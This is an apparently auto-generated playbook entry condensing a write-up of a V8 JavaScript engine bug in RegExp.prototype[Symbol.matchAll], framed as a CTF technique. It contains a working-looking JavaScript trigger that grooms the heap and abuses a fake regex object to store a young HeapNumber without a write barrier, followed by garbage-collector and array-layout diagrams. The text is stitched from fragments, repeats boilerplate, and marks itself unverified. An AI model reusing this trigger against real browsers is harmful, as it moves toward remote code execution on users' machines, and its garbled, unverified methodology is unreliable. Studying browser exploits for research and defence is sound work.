# From Regex to RCE - The bug itself

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4B8D9C0D5D2EABFE`
> Repository: Serotav/Writeups
> Original path: v8/CVE-2026-15776-From-Regex-To-Rce.md
> Source: https://github.com/Serotav/Writeups/blob/0c3be320dd47fb3351ed3682be93ef15836890bc/v8/CVE-2026-15776-From-Regex-To-Rce.md#the-bug-itself
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

The setup path of RegExp.prototype[Symbol.matchAll] obtains the matcher and iterator flags through separate operations: Basically when constructing the iterator, it creates its own copy of the RegExp "it was given".

## Concept

The setup path of RegExp.prototype[Symbol.matchAll] obtains the matcher and iterator flags through separate operations: Basically when constructing the iterator, it creates its own copy of the RegExp "it was given".

## Objective

Apply the documented Breaking the invariant technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- /Flags flags changes how the regex behaves:
- The bug itself
- The setup path of RegExp.prototype[Symbol.matchAll] obtains the matcher and iterator flags through separate operations: Basically when constructing the iterator, it creates its own
- Breaking the invariant
- After all that yapping we can finally start exploiting. TL;DR so far: we can store a young HeapNumber without emitting a write barrier.
- Exploitation

## Phases

### analysis: Recognize Exploitation

After all that yapping we can finally start exploiting. TL;DR so far: we can store a young HeapNumber without emitting a write barrier.

### exploitation: Exploitation

Apply the documented exploitation technique with challenge-specific parameters and inspect the result.

```js
function trash(count) {for (let i = 0; i < count; i++) new Array(0x1000).fill(1.1);}

const re = /(?:)/;
let victim = [1.22, 1.33, 1.44];

// Promote re and victim.
trash(36)
trash(36)

const fake = {
  flags: "g",
  lastIndex: 1073741823,
  constructor: {[Symbol.species]: function() { return re }},
};

RegExp.prototype[Symbol.matchAll].call(fake, "").next();
```

### analysis: Exploitation (implementation 2)

Apply the documented exploitation technique with challenge-specific parameters and inspect the result.

**Expected:** active:     A [H]
inactive:   B

-- first Scavenge --
active:     B
inactive:   A [H]

-- second Scavenge --
active:     A [H]    <- stale address can now be reused
inactive:   B

### analysis: Exploitation (implementation 3)

Apply the documented exploitation technique with challenge-specific parameters and inspect the result.

Documented artifact:
JSArray                         FixedDoubleArray
+-----------------+             +-----------------+
| map, properties |             | map, length     |
| elements, length| ----------> | element[0]      |
+-----------------+             | element[1]      |
                                +-----------------+

## Source

- Repository: `Serotav/Writeups`
- Path: `v8/CVE-2026-15776-From-Regex-To-Rce.md`
- Commit: `0c3be320dd47fb3351ed3682be93ef15836890bc`
- URL: https://github.com/Serotav/Writeups/blob/0c3be320dd47fb3351ed3682be93ef15836890bc/v8/CVE-2026-15776-From-Regex-To-Rce.md#the-bug-itself
- Source: https://github.com/Serotav/Writeups/blob/0c3be320dd47fb3351ed3682be93ef15836890bc/v8/CVE-2026-15776-From-Regex-To-Rce.md
- Source: https://github.com/Serotav/Writeups/blob/0c3be320dd47fb3351ed3682be93ef15836890bc/v8/CVE-2026-15776-From-Regex-To-Rce.md#breaking-the-invariant
- Source: https://github.com/Serotav/Writeups/blob/0c3be320dd47fb3351ed3682be93ef15836890bc/v8/CVE-2026-15776-From-Regex-To-Rce.md#exploitation

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
